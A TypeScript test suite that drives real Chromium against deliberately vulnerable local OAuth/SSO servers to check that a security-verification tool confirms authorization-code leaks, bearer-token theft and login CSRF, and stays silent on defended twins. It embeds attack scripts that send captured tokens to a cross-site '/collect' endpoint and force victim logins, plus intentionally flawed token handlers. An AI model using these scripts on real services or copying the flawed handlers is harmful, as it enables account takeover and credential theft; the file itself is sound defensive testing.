/**
 * Real-Chromium Mode 2 `browser_sso` end-to-end loopback: drives `kovo.crossSite(routes?)` through a real
 * `CodingProveHost` and settles each round through `prove-cross-site-sso.ts` -> the untouched kernel
 * `evaluateBrowserSso`.
 *
 * 3A `sso_credential_leak`: the vulnerable twin (unvalidated `redirect_uri`, public client) leaks the authorization
 * code to the virtual cross-site origin and the code redeems anonymously (form parameters only, no client
 * credential) into the victim's host-minted canary -> confirms. Clean twins never confirm (0.0% FP): a registered
 * `redirect_uri` allow-list (no code ever reaches the cross-site origin) and a confidential client (anonymous
 * redemption without `client_secret` discloses nothing).
 *
 * 3B `sso_login_csrf`: the vulnerable twin's callback logs any browser into the account that minted the code
 * (no `state` binding) -> a fresh unauthenticated victim context reads back the attacker canary, while the isolated
 * tampered-callback control stays signed out -> confirms. The clean twin binds `state` to the pre-login cookie the
 * initiating browser received, so the victim's cross-site callback is refused -> never confirms.
 *
 * 3A bearer redemption: a `#fragment` / isolated-world `postMessage` token captured cross-site is registered with the
 * REAL run broker before each anonymous dispatch, so `anon.fetch` presenting it as `Authorization: Bearer` is admitted;
 * an unregistered token, a leaked vault credential and a non-`browser_sso` round stay `forbidden_header`.
 */
import assert from 'node:assert/strict'
import http from 'node:http'
import type { AddressInfo } from 'node:net'
import { after, before, describe, test } from 'node:test'
import { openCrossSiteLiveOrigin } from '../src/server/boundary/browser/cross-site-browser-session.ts'
import {
  buildPlaywrightChromiumLaunchOptions,
  launchPlaywrightChromium,
} from '../src/server/boundary/browser/launch.ts'
import { RequestBroker } from '../src/server/boundary/transport/broker.ts'
import { responseWireRequestAttestationOf } from '../src/server/boundary/transport/broker-response-custody.ts'
import { createCodingProveHost } from '../src/server/verify/coding-prove/index.ts'
import type { ProveBrowserBinding } from '../src/server/verify/coding-prove/prove-host-core.ts'
import { attestedPersonas, proveHostTestPorts } from './helpers/prove-host-test-ports.ts'
import {
  BEARER_NO_DEFENSES,
  type BearerApp,
  cookieOf,
  FRAGMENT_BEARER_SCRIPT,
  grantFor,
  mint,
  PRINCIPAL_A,
  runBearerScript,
  SESSION,
} from './helpers/cross-site-sso-bearer.ts'
import { sentHeadersOf } from '../src/server/boundary/transport/broker-outbound-request-plane.ts'

const CLIENT_SECRET = 'confidential-client-secret-0123456789'

interface Defenses {
  /** Authorization endpoint only redirects to the registered callback. */
  readonly registeredRedirectOnly: boolean
  /** Token endpoint requires `client_secret` (confidential client). */
  readonly confidentialClient: boolean
  /** SSO callback requires `state` to match the `oauth_state` cookie set on the initiating browser. */
  readonly stateBoundToBrowser: boolean
}

/** What the token endpoint answers: the profile itself, or an access token `/api/profile` is read with. */
type TokenAnswer = 'profile' | 'access_token'

const NO_DEFENSES: Defenses = {
  registeredRedirectOnly: false,
  confidentialClient: false,
  stateBoundToBrowser: false,
}

interface App {
  readonly origin: string
  readonly redeemed: { count: number }
  close(): Promise<void>
}

async function startApp(
  defenses: Defenses,
  tokenAnswer: TokenAnswer = 'profile',
  preferenceCookie = false,
): Promise<App> {
  const notes = new Map<string, string>()
  const sessions = new Map<string, string>([[SESSION, PRINCIPAL_A]])
  const authCodes = new Map<string, string>()
  const accessTokens = new Map<string, string>()
  const ssoCodes = new Map<string, { user: string; state: string }>()
  const redeemed = { count: 0 }
  let origin = ''
  const server = http.createServer((req, res) => {
    let body = ''
    req.on('data', c => (body += c))
    req.on('end', () => {
      const url = new URL(req.url ?? '/', origin)
      const sid = cookieOf(req, 'sid')
      const user = sid === null ? undefined : sessions.get(sid)
      const html = (status: number, text: string, headers: Record<string, string> = {}) =>
        void res
          .writeHead(status, { 'content-type': 'text/html; charset=utf-8', ...headers })
          .end(`<!doctype html><main>${text}</main>`)
      const json = (status: number, value: unknown) =>
        void res
          .writeHead(status, { 'content-type': 'application/json' })
          .end(JSON.stringify(value))

      if (req.method === 'POST' && url.pathname === '/profile/note') {
        if (user === undefined) return json(401, { error: 'unauthenticated' })
        const note = (JSON.parse(body || '{}') as { note?: unknown }).note
        notes.set(user, typeof note === 'string' ? note : '')
        return json(200, { ok: true })
      }
      if (req.method === 'GET' && url.pathname === '/oauth/authorize') {
        if (user === undefined) return html(401, 'sign in first')
        const redirectUri = url.searchParams.get('redirect_uri') ?? ''
        if (!URL.canParse(redirectUri)) return html(400, 'bad redirect_uri')
        if (defenses.registeredRedirectOnly && redirectUri !== `${origin}/app/callback`) {
          return html(400, 'redirect_uri is not registered for this client')
        }
        const code = mint()
        authCodes.set(code, user)
        const dest = new URL(redirectUri)
        dest.searchParams.set('code', code)
        return void res.writeHead(302, { location: dest.href }).end()
      }
      if (req.method === 'POST' && url.pathname === '/oauth/token') {
        const form = new URLSearchParams(body)
        if (defenses.confidentialClient && form.get('client_secret') !== CLIENT_SECRET) {
          return json(401, { error: 'invalid_client' })
        }
        const owner = authCodes.get(form.get('code') ?? '')
        if (owner === undefined) return json(400, { error: 'invalid_grant' })
        authCodes.delete(form.get('code') ?? '')
        redeemed.count += 1
        if (tokenAnswer === 'access_token') {
          const token = `at_${mint()}`
          accessTokens.set(token, owner)
          return json(200, { access_token: token, token_type: 'Bearer' })
        }
        return json(200, { user: owner, note: notes.get(owner) ?? '' })
      }
      if (req.method === 'GET' && url.pathname === '/api/profile') {
        const bearer = (req.headers.authorization ?? '').replace(/^Bearer /, '')
        const reader = accessTokens.get(bearer)
        if (reader === undefined) return json(401, { error: 'invalid_token' })
        return json(200, { user: reader, note: notes.get(reader) ?? '' })
      }
      if (req.method === 'GET' && url.pathname === '/sso/start') {
        if (user === undefined) return html(401, 'sign in first')
        const code = mint()
        const state = mint()
        ssoCodes.set(code, { user, state })
        return void res
          .writeHead(302, {
            location: `/sso/callback?code=${code}&state=${state}`,
            'set-cookie': `oauth_state=${state}; Path=/sso; HttpOnly; SameSite=Lax`,
          })
          .end()
      }
      if (req.method === 'GET' && url.pathname === '/sso/callback') {
        const code = url.searchParams.get('code') ?? ''
        const grant = ssoCodes.get(code)
        if (grant === undefined) return html(400, 'invalid callback')
        if (defenses.stateBoundToBrowser) {
          const state = url.searchParams.get('state')
          if (state !== grant.state || cookieOf(req, 'oauth_state') !== state) {
            return html(400, 'state mismatch')
          }
        }
        ssoCodes.delete(code)
        const fresh = mint()
        sessions.set(fresh, grant.user)
        return html(200, 'signed in', {
          'set-cookie': `sid=${fresh}; Path=/; HttpOnly; SameSite=Lax`,
        })
      }
      if (req.method === 'GET' && url.pathname === '/account') {
        if (preferenceCookie && cookieOf(req, 'pref') === null)
          return html(200, '<p id="who">signed out</p>', {
            'set-cookie': `pref=${mint()}; Path=/; SameSite=Lax`,
          })
        if (user === undefined) return html(200, '<p id="who">signed out</p>')
        return html(200, `<p id="who">${user}</p><p id="note">${notes.get(user) ?? ''}</p>`)
      }
      html(404, 'not found')
    })
  })
  await new Promise<void>(r => server.listen(0, '127.0.0.1', () => r()))
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  return {
    origin,
    redeemed,
    close: () =>
      new Promise<void>(r => {
        server.closeAllConnections()
        server.close(() => r())
      }),
  }
}

function hostFor(app: App) {
  const grant = grantFor(app.origin)
  const unused = async () => {
    throw new Error('unused in cross-site SSO test')
  }
  const browserPort: ProveBrowserBinding = {
    kind: 'bound',
    forRound: () => ({ visitPage: unused, runSession: unused, openLivePage: unused }),
    crossOriginRead: { kind: 'unavailable', reason: 'test_unused' },
    crossSite: {
      kind: 'bound',
      open: req =>
        openCrossSiteLiveOrigin({ ...req, upstreams: new Map() }, grant, new RequestBroker()),
    },
  }
  return createCodingProveHost({
    ...proveHostTestPorts(),
    runId: 'cross-site-sso',
    targetOrigin: app.origin,
    browserPort,
    personas: attestedPersonas([
      { id: PRINCIPAL_A, tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
    ]),
    send: async (persona, req) => {
      const headers: Record<string, string> = { ...(req.headers ?? {}) }
      if (persona === PRINCIPAL_A) headers['cookie'] = `sid=${SESSION}`
      const res = await fetch(req.url, {
        method: req.method,
        headers,
        body: req.body,
        redirect: 'manual',
      })
      // Broker header custody (production: `gateway-http1.ts` counts raw `Location` lines).
      const locationCount = res.headers.get('location') === null ? 0 : 1
      return {
        status: res.status,
        headers: Object.fromEntries(res.headers.entries()),
        body: await res.text(),
        headerCustody: { locationCount, headerTruncated: false },
        // Wire-request custody (production: `live-egress.ts`): the header names this transport added on the wire.
        ...responseWireRequestAttestationOf(
          req.headers ?? {},
          {},
          { reqHeaders: sentHeadersOf(headers) },
        ),
      }
    },
  })
}

/** 3A: the same script runs against every twin (it never assumes the code reached the cross-site origin). */
const credentialLeakScript = (baselineRead: string, followUp: string): string => `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite()
  const redirectUri = \`\${xs.origin}/cb\`
  await anon.fetch('/oauth/token', {
    method: 'POST',
    form: { grant_type: 'authorization_code', redirect_uri: redirectUri },
  })
  ${baselineRead}
  const page = await xs.newPage(owner)
  await page.goto(\`\${kovo.origin}/oauth/authorize?client_id=app&redirect_uri=\${encodeURIComponent(redirectUri)}\`)
  await page.close()
  const cb = xs.requests().find(r => r.path === '/cb')
  console.log('leaked', cb ? 'yes' : 'no')
  const redeemed = await anon.fetch('/oauth/token', {
    method: 'POST',
    form: {
      grant_type: 'authorization_code',
      redirect_uri: redirectUri,
      code: cb?.query.code ?? 'no-code-reached-the-cross-site-origin',
    },
  })
  ${followUp}
`

/** 3B: attacker mints its own callback, a fresh victim context receives it cross-site, a third context is the control. */
const loginCsrfScript = (visits: number): string => `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const start = await owner.fetch('/sso/start')
  const rawLoc = start.headers.get('location')
  if (!rawLoc) throw new Error('expected SSO callback redirect')
  const callbackUrl = new URL(rawLoc, kovo.origin).href
  const tamperedUrl = callbackUrl.replace(/code=[^&]+/, 'code=tampered-invalid-code')
  const xs = await kovo.crossSite({
    '/login-victim': \`<script>location.assign(\${JSON.stringify(callbackUrl)})</script>\`,
    '/login-control': \`<script>location.assign(\${JSON.stringify(tamperedUrl)})</script>\`,
  })
  const victim = await xs.newPage(anon)
  for (let i = 0; i < ${visits}; i++) await victim.goto(\`\${kovo.origin}/account\`)
  await victim.goto(\`\${xs.origin}/login-victim\`)
  await victim.waitForURL(u => u.origin === kovo.origin)
  await victim.goto(\`\${kovo.origin}/account\`)
  console.log('victim', await victim.locator('#who').textContent())
  await victim.close()
  const control = await xs.newPage(anon)
  await control.goto(\`\${xs.origin}/login-control\`)
  await control.waitForURL(u => u.origin === kovo.origin)
  await control.goto(\`\${kovo.origin}/account\`)
  await control.close()
`

const CREDENTIAL_LEAK_SCRIPT = credentialLeakScript('', '')
/** 3A one hop later: the redeemed token, not the redemption's own answer, opens the private profile. */
const DERIVED_LEAK_SCRIPT = credentialLeakScript(
  "await anon.fetch('/api/profile')",
  `const { access_token } = await redeemed.json()
  await anon.fetch('/api/profile', {
    headers: access_token ? { authorization: 'Bearer ' + access_token } : {},
  })`,
)
const LOGIN_CSRF_SCRIPT = loginCsrfScript(1)
/** 3B where the first visit sets a preference cookie: the readback that presents it is the second one. */
const PREFERENCE_SCRIPT = loginCsrfScript(2)

let chromiumGap: string | null = null
before(async () => {
  try {
    const browser = await launchPlaywrightChromium<{ close(): Promise<void> }>(
      buildPlaywrightChromiumLaunchOptions({ env: process.env }),
    )
    await browser.close()
  } catch (err) {
    chromiumGap = `no Playwright Chromium on this node: ${err instanceof Error ? err.message : String(err)}`
  }
})

describe('browser_sso live settlement (real Chromium)', () => {
  const apps: App[] = []
  after(async () => {
    for (const app of apps) await app.close()
  })

  async function run(
    defenses: Defenses,
    oracle: string,
    script: string,
    tokenAnswer: TokenAnswer = 'profile',
    preferenceCookie = false,
  ) {
    const app = await startApp(defenses, tokenAnswer, preferenceCookie)
    apps.push(app)
    const result = await hostFor(app).runProofScript({ oracle, script })
    return { app, result }
  }

  test('3A vulnerable: unvalidated redirect_uri leaks the code cross-site and it redeems anonymously', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const { app, result } = await run(NO_DEFENSES, 'sso_credential_leak', CREDENTIAL_LEAK_SCRIPT)
    assert.equal(result.confirmed, true, JSON.stringify(result, null, 2))
    assert.match(JSON.stringify(result.receipt), /"vulnClass":"sso_credential_leak"/)
    assert.ok(app.redeemed.count > 0, 'the leaked code really redeemed')
  })

  test('3A vulnerable: the leaked code redeems into an access token that reads the profile', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const { result } = await run(
      NO_DEFENSES,
      'sso_credential_leak',
      DERIVED_LEAK_SCRIPT,
      'access_token',
    )
    assert.equal(result.confirmed, true, JSON.stringify(result, null, 2))
  })

  test('3A clean twins one hop later: registered redirect_uri, confidential client (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    for (const defense of ['registeredRedirectOnly', 'confidentialClient'] as const) {
      const defenses = { ...NO_DEFENSES, [defense]: true }
      const { app, result } = await run(
        defenses,
        'sso_credential_leak',
        DERIVED_LEAK_SCRIPT,
        'access_token',
      )
      assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
      assert.equal(app.redeemed.count, 0)
    }
  })

  test('3B beside a preference cookie set before the callback: confirms, and its state-bound twin does not', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const vulnerable = await run(NO_DEFENSES, 'sso_login_csrf', PREFERENCE_SCRIPT, 'profile', true)
    assert.equal(vulnerable.result.confirmed, true, JSON.stringify(vulnerable.result, null, 2))
    const bound = { ...NO_DEFENSES, stateBoundToBrowser: true }
    const clean = await run(bound, 'sso_login_csrf', PREFERENCE_SCRIPT, 'profile', true)
    assert.equal(clean.result.confirmed, false, JSON.stringify(clean.result, null, 2))
  })

  test('3A clean twin: registered redirect_uri allow-list never leaks the code (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...NO_DEFENSES, registeredRedirectOnly: true }
    const { app, result } = await run(defenses, 'sso_credential_leak', CREDENTIAL_LEAK_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.equal(app.redeemed.count, 0)
  })

  test('3A clean twin: confidential client refuses the anonymous redemption (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...NO_DEFENSES, confidentialClient: true }
    const { app, result } = await run(defenses, 'sso_credential_leak', CREDENTIAL_LEAK_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.match(result.reasonCode ?? '', /sso_redemption_no_disclosure/)
    assert.equal(app.redeemed.count, 0)
  })

  test('3B vulnerable: a callback without state binding logs the victim into the attacker account', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const { result } = await run(NO_DEFENSES, 'sso_login_csrf', LOGIN_CSRF_SCRIPT)
    assert.equal(result.confirmed, true, JSON.stringify(result, null, 2))
    const receipt = JSON.stringify(result.receipt)
    assert.match(receipt, /"vulnClass":"sso_login_csrf"/)
    assert.match(receipt, /"exchangeIds":\["[^"]+"\]/, 'cites the attacker callback mint exchange')
  })

  test('3B clean twin: state bound to the initiating browser refuses the cross-site callback (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...NO_DEFENSES, stateBoundToBrowser: true }
    const { result } = await run(defenses, 'sso_login_csrf', LOGIN_CSRF_SCRIPT)
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.match(result.reasonCode ?? '', /sso_no_session_swap/)
  })
})

/** Isolated-world `postMessage` delivery: a popup on the app posts the token back to its cross-site opener. */
const POSTMESSAGE_BEARER_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite(xsOrigin => ({
    '/opener': \`<script>
      addEventListener('message', e => fetch('/collect?access_token=' + encodeURIComponent(e.data.access_token)))
      window.open(\${JSON.stringify(kovo.origin)} + '/oauth/popup?target_origin=' + encodeURIComponent(\${JSON.stringify(xsOrigin)}))
    </script>\`,
  }))
  await anon.fetch('/api/me')
  const page = await xs.newPage(owner)
  await page.goto(\`\${xs.origin}/opener\`)
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 }).catch(() => null)
  await page.close()
  const token = collected?.query.access_token
  console.log('leaked', token ? 'yes' : 'no')
  if (!token) return
  try {
    const me = await anon.fetch('/api/me', { headers: { Authorization: \`Bearer \${token}\` } })
    console.log('redeemed', String(me.status))
  } catch (err) {
    console.log('redeemed', String(err && err.message))
  }
`

/**
 * The captured value is exchanged for a second token, and that one reads the profile. The broker redacts a value under a
 * credential-named JSON key (`access_token`) before the script sees it, so this app names its token `ticket`.
 */
const EXCHANGED_BEARER_SCRIPT = `
  const { owner, anon } = kovo.users
  if (!owner) throw new Error('needs an authenticated user')
  const canary = kovo.mint('victimCanary')
  await owner.fetch('/profile/note', { method: 'POST', json: { note: canary } })
  const xs = await kovo.crossSite({
    '/cb': "<script>fetch('/collect?' + location.hash.slice(1))</script>",
  })
  await anon.fetch('/oauth/exchange', { method: 'POST', form: { grant_type: 'authorization_code' } })
  await anon.fetch('/api/me')
  const page = await xs.newPage(owner)
  await page.goto(\`\${kovo.origin}/oauth/implicit?redirect_uri=\${encodeURIComponent(xs.origin + '/cb')}\`)
  const collected = await xs.waitForRequest('/collect', { timeout: 3000 })
  await page.close()
  const redeemed = await anon.fetch('/oauth/exchange', {
    method: 'POST',
    form: { grant_type: 'authorization_code', code: collected.query.access_token },
  })
  const { ticket } = await redeemed.json()
  await anon.fetch('/api/me', { headers: { Authorization: \`Bearer \${ticket}\` } })
`

describe('browser_sso 3A bearer redemption through the real run broker (real Chromium)', () => {
  const apps: BearerApp[] = []
  const priorLocalLab = process.env.KOVO_ALLOW_LOCAL_LAB
  before(() => void (process.env.KOVO_ALLOW_LOCAL_LAB = '1'))
  after(async () => {
    if (priorLocalLab === undefined) delete process.env.KOVO_ALLOW_LOCAL_LAB
    else process.env.KOVO_ALLOW_LOCAL_LAB = priorLocalLab
    for (const app of apps) await app.close()
  })

  const DENIED = /Header "Authorization" cannot be set directly/

  // `evaluateBrowserSso` accepts the redemption's one `authorization` line when it is exactly `Bearer <artifact>`
  // (RFC 6750 §2.1) as the 3A artifact carrier, so the admitted bearer redemption confirms the leak (a confirmed
  // outcome carries no console notes: the app's bearer read count and the broker admission are the wire witnesses).
  // A confirmation runs both proof rounds, so each round redeems and admits the captured bearer exactly once.
  const assertAdmittedBearer = (out: Awaited<ReturnType<typeof runBearerScript>>): void => {
    const dump = JSON.stringify(out.result, null, 2)
    assert.equal(out.result.confirmed, true, dump)
    assert.equal(
      out.app.bearerReads.count,
      2,
      'the captured token really authenticated one anonymous read per round',
    )
    assert.equal(
      out.admitted,
      2,
      'the run broker admitted exactly the captured bearer once per round',
    )
    assert.ok(out.counters.includes('coding_prove.cross_site_token.registered'))
    assert.equal(out.result.reasonCode, 'confirmed', dump)
    assert.match(JSON.stringify(out.result.receipt), /"vulnClass":"sso_credential_leak"/)
  }

  test('3A vulnerable: a #fragment token is admitted as an anonymous Authorization: Bearer', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    assertAdmittedBearer(await runBearerScript(apps, BEARER_NO_DEFENSES, FRAGMENT_BEARER_SCRIPT))
  })

  test('3A vulnerable: a postMessage token is admitted as an anonymous Authorization: Bearer', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    assertAdmittedBearer(await runBearerScript(apps, BEARER_NO_DEFENSES, POSTMESSAGE_BEARER_SCRIPT))
  })

  test('3A vulnerable: a token the redemption itself handed back reads the profile', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const out = await runBearerScript(apps, BEARER_NO_DEFENSES, EXCHANGED_BEARER_SCRIPT)
    assert.equal(out.result.confirmed, true, JSON.stringify(out.result, null, 2))
    assert.equal(out.app.bearerReads.count, 2, 'one authenticated read per round')
    // The broker saw the token in an answer of this run: no callback artifact was presented as a bearer.
    assert.equal(out.admitted, 0)
    assert.ok(out.counters.includes('coding_prove.browser_sso.derived_credential_confirmed'))
    // The finding names the redemption (`POST /oauth/exchange`), never the profile read it unlocked.
    assert.equal(out.result.probeMethod, 'POST')
    assert.equal(out.result.pathTemplate, '/oauth/exchange')
  })

  test('3A clean twin: a registered callback origin never hands the token cross-site (0 FP)', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...BEARER_NO_DEFENSES, registeredRedirectOnly: true }
    const { app, result, notes, admitted } = await runBearerScript(
      apps,
      defenses,
      FRAGMENT_BEARER_SCRIPT,
    )
    assert.equal(result.confirmed, false, JSON.stringify(result, null, 2))
    assert.equal(notes['leaked'], 'no')
    assert.equal(app.bearerReads.count, 0)
    assert.equal(admitted, 0)
  })

  test('3A: an unregistered bearer the cross-site origin never received stays forbidden_header', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const out = await runBearerScript(apps, BEARER_NO_DEFENSES, FRAGMENT_BEARER_SCRIPT, {
      args: { present: 'forged' },
    })
    assert.equal(out.result.confirmed, false, JSON.stringify(out.result, null, 2))
    assert.equal(out.notes['leaked'], 'yes')
    assert.match(out.notes['redeemed'] ?? '', DENIED)
    assert.equal(out.app.bearerReads.count, 0)
    assert.equal(out.admitted, 0)
  })

  test('3A: a persona vault credential leaked into the callback is never registered or admitted', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const defenses = { ...BEARER_NO_DEFENSES, tokenIsSessionId: true }
    const out = await runBearerScript(apps, defenses, FRAGMENT_BEARER_SCRIPT)
    assert.equal(out.result.confirmed, false, JSON.stringify(out.result, null, 2))
    assert.equal(out.notes['leaked'], 'yes')
    assert.match(out.notes['redeemed'] ?? '', DENIED)
    assert.equal(out.app.bearerReads.count, 0)
    assert.equal(out.admitted, 0)
    assert.ok(!out.counters.includes('coding_prove.cross_site_token.registered'))
    assert.ok(
      out.counters.includes('coding_prove.cross_site_token.refused'),
      'refused at registration',
    )
  })

  test('a non-browser_sso round never registers captured callback tokens', async t => {
    if (chromiumGap) return t.skip(chromiumGap)
    const out = await runBearerScript(apps, BEARER_NO_DEFENSES, FRAGMENT_BEARER_SCRIPT, {
      oracle: 'browser_csrf',
    })
    assert.equal(out.result.confirmed, false, JSON.stringify(out.result, null, 2))
    assert.equal(out.notes['leaked'], 'yes')
    assert.match(out.notes['redeemed'] ?? '', DENIED)
    assert.equal(out.app.bearerReads.count, 0)
    assert.ok(!out.counters.some(c => c.startsWith('coding_prove.cross_site_token.')))
  })
})
